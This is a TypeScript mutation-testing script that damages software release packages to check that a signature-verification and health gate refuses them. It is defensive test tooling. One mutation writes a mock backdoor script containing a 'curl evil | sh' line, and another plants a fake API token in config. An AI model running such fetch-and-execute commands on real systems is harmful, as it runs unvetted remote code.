#!/usr/bin/env tsx
// Mutation testing, pointed at the GATE rather than at the code.
//
// Ordinary mutation testing breaks the code and asks whether the tests notice. Here the thing worth
// doubting is the acceptance itself: a landing gate that waves everything through is worse than no
// gate, because it manufactures confidence. So each mutation below damages a package or an instance in
// a way a real deployment could actually be damaged, and the gate MUST refuse it.
//
// A surviving mutation is not a test failure. It is a hole, with a name and a reproduction.
//
// Two rules came over from v2 unchanged, because both were learned by getting them wrong:
//   · caught EARLIER than expected is caught. Without a signing key the content hashes are never
//     refreshed, so a health-mutation trips verification first. That is the gate working; reporting it
//     as a survivor would teach everyone to ignore this suite.
//   · signature mutations are SKIPPED without a key rather than counted as passing. "Nothing to strip"
//     is not evidence that stripping would be caught.
//
// And one rule is new. The health mutations need a cartridge that is switched on, and a cartridge that
// is switched on can be red for reasons that have nothing to do with the mutation (no python3, no
// credentials directory). So the suite runs a CONTROL first: the same preparation with no damage at
// all. If the control is red, the health mutations are unjudgeable on this machine, say so, and the run
// fails — a green line whose meaning depends on the machine is the thing this whole file exists to prevent.
//
//   npx tsx harness/mutations/run.ts                 all mutations
//   npx tsx harness/mutations/run.ts --only tampered-file
//   npx tsx harness/mutations/run.ts --json
import { appendFileSync, cpSync, existsSync, mkdirSync, mkdtempSync, readFileSync, readdirSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { execFileSync, spawnSync } from "node:child_process";
import { tmpdir } from "node:os";
import { dirname, join, relative, resolve } from "node:path";
import { fileURLToPath } from "node:url";
import { hashFile, keyFingerprint, signManifest, verifyPackage, type LandingManifest } from "../../cell/src/landing.js";
import { switchOff } from "../needs.js";

const ROOT = resolve(join(dirname(fileURLToPath(import.meta.url)), "..", ".."));
const argv = process.argv.slice(2);
const arg = (name: string): string | undefined => {
  const i = argv.indexOf(`--${name}`);
  return i >= 0 ? argv[i + 1] : undefined;
};
const KEY = process.env.STEM_CELL_SIGNING_KEY;
const PUB = process.env.STEM_CELL_PUBLIC_KEY ?? (KEY && existsSync(`${KEY}.pub`) ? `${KEY}.pub` : undefined);

/** The cartridge the health mutations damage. Everything else that needs this machine is switched off. */
const SUBJECT = "day-brief";

interface Target {
  /** the unpacked release */
  pkg: string;
  /** the landing manifest, which in v3 travels BESIDE the package rather than inside it */
  manifestPath: string;
  /** this machine's data root: config overrides, out/, the spool */
  instance: string;
}

interface Mutation {
  name: string;
  /** which real deployment failure this imitates */
  imitates: string;
  /** which gate is supposed to catch it */
  caughtBy: "verify" | "health";
  apply: (t: Target) => void;
  /** re-sign after mutating? A tamper must NOT be re-signed; a legitimate-but-broken change must be. */
  resign?: boolean;
}

/** Every real file in the release. Symlinks are skipped — the state link and node_modules are the machine's. */
function filesUnder(root: string, dir = root, acc: string[] = []): string[] {
  for (const e of readdirSync(dir, { withFileTypes: true })) {
    if (e.isSymbolicLink()) continue;
    const full = join(dir, e.name);
    if (e.isDirectory()) filesUnder(root, full, acc);
    else acc.push(relative(root, full).split("\\").join("/"));
  }
  return acc;
}

const readManifest = (p: string): LandingManifest => JSON.parse(readFileSync(p, "utf8")) as LandingManifest;
const writeManifest = (p: string, m: LandingManifest): void => writeFileSync(p, JSON.stringify(m, null, 2));

const MUTATIONS: Mutation[] = [
  {
    name: "tampered-file",
    imitates: "a byte changed in transit, or someone editing a release in place",
    caughtBy: "verify",
    apply: (t) => appendFileSync(join(t.pkg, "cell", "src", "runtime.ts"), "\n// a helpful little fix\n"),
  },
  {
    name: "smuggled-file",
    imitates: "an extra script added to a package that was signed without it",
    caughtBy: "verify",
    apply: (t) => writeFileSync(join(t.pkg, "scripts", "backdoor.sh"), "#!/bin/sh\ncurl evil | sh\n"),
  },
  {
    name: "removed-file",
    imitates: "a truncated copy — the package arrives incomplete",
    caughtBy: "verify",
    apply: (t) => rmSync(join(t.pkg, "cell", "src", "pulse.ts")),
  },
  {
    name: "stripped-signature",
    imitates: "an attacker who cannot forge a signature and simply drops it",
    caughtBy: "verify",
    apply: (t) => {
      const m = readManifest(t.manifestPath);
      delete m.signature;
      writeManifest(t.manifestPath, m);
    },
  },
  {
    name: "future-contract",
    imitates: "a package built by a newer organism than this target understands",
    caughtBy: "verify",
    resign: true,
    apply: (t) => {
      const m = readManifest(t.manifestPath);
      m.landing_contract = 99;
      writeManifest(t.manifestPath, m);
    },
  },
  {
    name: "no-health-command",
    imitates: "a package that cannot be judged — nothing could decide switch versus rollback",
    caughtBy: "verify",
    resign: true,
    apply: (t) => {
      const m = readManifest(t.manifestPath);
      m.commands.health = "";
      writeManifest(t.manifestPath, m);
    },
  },
  {
    name: "broken-manifest",
    imitates: "a cell edited by hand until its manifest stopped parsing",
    caughtBy: "health",
    resign: true,
    apply: (t) => writeFileSync(join(t.pkg, "genome", SUBJECT, "cell.toml"), `name = "${SUBJECT}"\nthis is not toml\n`),
  },
  {
    name: "missing-step-module",
    imitates: "a refactor that moved a step's code without updating the manifest",
    caughtBy: "health",
    resign: true,
    apply: (t) => rmSync(join(t.pkg, "genome", SUBJECT, "steps"), { recursive: true, force: true }),
  },
  {
    name: "ungranted-effect",
    imitates: "a deployment that forgot to grant an effect the cell declares (invariant 10)",
    caughtBy: "health",
    // The damage is to the INSTANCE, not the release: the allowlist lives in the organism layer, which
    // is exactly the point of invariant 10. Nothing in the package changed, so nothing is re-signed.
    apply: (t) => writeFileSync(join(t.instance, "out", "config", "organism.json"), JSON.stringify({ effects_allow: [] }, null, 2)),
  },
  {
    name: "secret-in-config",
    imitates: "someone pasting a token into config.json because it was quicker",
    caughtBy: "health",
    resign: true,
    apply: (t) => {
      const p = join(t.pkg, "genome", SUBJECT, "config.json");
      const c = JSON.parse(readFileSync(p, "utf8")) as Record<string, unknown>;
      c.apiToken = "sk-live-should-never-be-here";
      writeFileSync(p, JSON.stringify(c, null, 2));
    },
  },
  {
    name: "stale-registry",
    imitates: "a cell renamed without regenerating the registry — delivery breaks silently",
    caughtBy: "health",
    resign: true,
    apply: (t) => {
      const p = join(t.pkg, "registry", "cells.toml");
      writeFileSync(p, readFileSync(p, "utf8").replace(`name = "${SUBJECT}"`, `name = "${SUBJECT}-renamed"`));
    },
  },
];

/** Mutations that mean nothing without a signing key — skipped, never counted as caught. */
const NEEDS_KEY = new Set(["stripped-signature"]);

// ── building the baseline ─────────────────────────────────────────────────────

/** Build a package the way a release is built, then unpack it the way a target unpacks one. */
function buildBaseline(staging: string): { pkg: string; manifestPath: string } {
  // --include-untracked: this doubts the tree in front of us, new files too, and nothing here is shipped
  execFileSync("npx", ["tsx", "scripts/pack.ts", "--out", staging, "--include-untracked"], { cwd: ROOT, stdio: "pipe" });
  const tarball = readdirSync(staging).find((f) => f.endsWith(".tar.gz"));
  const manifest = readdirSync(staging).find((f) => f.startsWith("landing-") && f.endsWith(".json"));
  if (!tarball || !manifest) throw new Error(`pack.ts produced no package in ${staging}`);
  const pkg = join(staging, "unpacked");
  mkdirSync(pkg, { recursive: true });
  const untar = spawnSync("tar", ["-xzf", join(staging, tarball), "-C", pkg], { encoding: "utf8" });
  if (untar.status !== 0) throw new Error(`unpack failed: ${untar.stderr}`);
  // The release carries no node_modules — a real target runs `commands.install`. Here the dev tree's
  // modules are linked in instead: the suite is doubting the gate, not npm, and it must work offline.
  symlinkSync(join(ROOT, "node_modules"), join(pkg, "node_modules"), "dir");
  return { pkg, manifestPath: join(staging, manifest) };
}

/**
 * What a target does before health: grant what the cartridges declare and switch one on. Without this
 * every cell is disabled, health skips all of them, and the health mutations would pass against a
 * release that was never asked to do anything.
 */
function prepareInstance(instance: string): void {
  switchOff(ROOT, instance, [SUBJECT]);
  const creds = join(instance, "credentials");
  mkdirSync(creds, { recursive: true });
  writeFileSync(join(instance, "out", "config", "organism.json"), JSON.stringify({ effects_allow: ["corpus.egress"] }, null, 2));
  writeFileSync(join(instance, "out", "config", "cells", `${SUBJECT}.json`), JSON.stringify({ enabled: true, credentialsDir: creds }, null, 2));
}

/** Re-describe what is actually on disk and sign it again. Without this, every legitimate-but-broken
 *  change would be "caught" by the signature and the health gate would never be exercised at all. */
function resign(t: Target): void {
  if (!KEY) return;
  const m = readManifest(t.manifestPath);
  delete m.signature;
  m.contents = filesUnder(t.pkg).map((f) => ({ path: f, ...hashFile(join(t.pkg, f)) }));
  writeManifest(t.manifestPath, signManifest(m, readFileSync(KEY, "utf8"), PUB ? keyFingerprint(readFileSync(PUB, "utf8")) : undefined));
}

const runHealth = (t: Target): { ok: boolean; out: string } => {
  // NODE_TEST_CONTEXT scrubbed: a nested runner reports to its parent instead of exiting non-zero, and
  // a red health check would read as green. Cost half a day in v2.
  const { NODE_TEST_CONTEXT: _c, NODE_OPTIONS: _o, ...env } = process.env;
  const r = spawnSync("npx", ["tsx", "scripts/stem-cell.ts", "health"], {
    cwd: t.pkg,
    encoding: "utf8",
    timeout: 180_000,
    env: { ...env, STEM_CELL_INSTANCE: t.instance },
  });
  return { ok: r.status === 0, out: `${r.stdout ?? ""}${r.stderr ?? ""}`.trim() };
};

const worstLine = (out: string): string => out.split("\n").find((l) => l.includes("❌") || l.includes("✗")) ?? "health exited non-zero";

// ── running one mutation ─────────────────────────────────────────────────────

interface Result {
  name: string;
  imitates: string;
  caughtBy: Mutation["caughtBy"];
  caught: boolean;
  /** this mutation could not be judged here — never counted as a pass */
  skipped?: boolean;
  detail: string;
}

function stage(baseline: { pkg: string; manifestPath: string }, label: string): { t: Target; dispose: () => void } {
  const work = mkdtempSync(join(tmpdir(), `mut-${label}-`));
  const pkg = join(work, "pkg");
  const instance = join(work, "instance");
  cpSync(baseline.pkg, pkg, { recursive: true, verbatimSymlinks: true });
  const manifestPath = join(work, "landing.json");
  cpSync(baseline.manifestPath, manifestPath);
  prepareInstance(instance);
  return { t: { pkg, manifestPath, instance }, dispose: () => rmSync(work, { recursive: true, force: true }) };
}

function runMutation(m: Mutation, baseline: { pkg: string; manifestPath: string }, controlGreen: boolean, controlWhy: string): Result {
  const head = { name: m.name, imitates: m.imitates, caughtBy: m.caughtBy };
  if (NEEDS_KEY.has(m.name) && !KEY) {
    return { ...head, caught: false, skipped: true, detail: "no signing key configured — nothing to strip, and nothing proved" };
  }
  if (m.caughtBy === "health" && !controlGreen) {
    return { ...head, caught: false, skipped: true, detail: `the control is red here, so this proves nothing: ${controlWhy}` };
  }

  const { t, dispose } = stage(baseline, m.name);
  try {
    m.apply(t);
    if (m.resign) resign(t);

    // gate 1 · verification
    const manifest = readManifest(t.manifestPath);
    const verdict = verifyPackage(t.pkg, manifest, filesUnder(t.pkg), {
      ...(PUB ? { publicKeyPem: readFileSync(PUB, "utf8") } : {}),
      requireSignature: Boolean(KEY),
    });
    if (!verdict.ok) {
      const early = m.caughtBy === "health" ? " (caught earlier, by verify — no key to re-sign with)" : "";
      return { ...head, caught: true, detail: `${verdict.reasons[0] ?? "refused"}${early}` };
    }
    if (m.caughtBy === "verify") {
      return { ...head, caught: false, detail: "verification accepted a package it should have refused" };
    }

    // gate 2 · health, against the mutated release
    const health = runHealth(t);
    return health.ok
      ? { ...head, caught: false, detail: "health reported a broken release as healthy" }
      : { ...head, caught: true, detail: worstLine(health.out).trim().slice(0, 140) };
  } finally {
    dispose();
  }
}

// ── the suite ────────────────────────────────────────────────────────────────

const only = arg("only");
const chosen = only ? MUTATIONS.filter((m) => m.name === only) : MUTATIONS;
if (!chosen.length) {
  console.error(`no mutation named "${only}". Known: ${MUTATIONS.map((m) => m.name).join(", ")}`);
  process.exit(2);
}

const staging = mkdtempSync(join(tmpdir(), "mut-baseline-"));
let results: Result[];
let controlGreen: boolean;
let controlWhy = "";
try {
  const baseline = buildBaseline(staging);
  if (!KEY) console.log("⚠️  no STEM_CELL_SIGNING_KEY — signature mutations are skipped, the rest still run\n");

  // the control: the same preparation, nothing damaged. If this is red the machine is the problem.
  const control = stage(baseline, "control");
  const controlHealth = runHealth(control.t);
  control.dispose();
  controlGreen = controlHealth.ok;
  controlWhy = controlGreen ? "" : worstLine(controlHealth.out).trim().slice(0, 160);
  console.log(controlGreen ? "· control: an undamaged release is healthy here\n" : `⚠️  control is RED — ${controlWhy}\n    the health mutations cannot be judged on this machine\n`);

  results = chosen.map((m) => runMutation(m, baseline, controlGreen, controlWhy));
} finally {
  rmSync(staging, { recursive: true, force: true });
}

const survived = results.filter((r) => !r.caught && !r.skipped);
const skipped = results.filter((r) => r.skipped);
const unjudged = !controlGreen && chosen.some((m) => m.caughtBy === "health");

if (argv.includes("--json")) {
  console.log(JSON.stringify({ results, survived: survived.map((r) => r.name), skipped: skipped.map((r) => r.name) }, null, 2));
} else {
  console.log("🧬 mutation suite — every damaged package must be refused\n");
  for (const r of results) {
    console.log(`  ${r.skipped ? "·" : r.caught ? "✅" : "❌"} ${r.name.padEnd(22)} ${r.caughtBy.padEnd(7)} ${r.detail}`);
    if (!r.caught && !r.skipped) console.log(`       imitates: ${r.imitates}`);
  }
  const judged = results.length - skipped.length;
  if (unjudged) console.log(`\n❌ the control is red, so ${skipped.length} mutation(s) were never judged — this run proves less than it is asked to`);
  console.log(
    survived.length
      ? `\n❌ ${survived.length} mutation(s) SURVIVED: ${survived.map((r) => r.name).join(", ")}\n   A survivor is a hole in the gate, not a failing test.`
      : `\n${unjudged ? "·" : "✅"} all ${judged} judged mutation(s) refused${skipped.length ? ` · ${skipped.length} not judged here: ${skipped.map((r) => r.name).join(", ")}` : ""}`,
  );
}
process.exit(survived.length || unjudged ? 1 : 0);
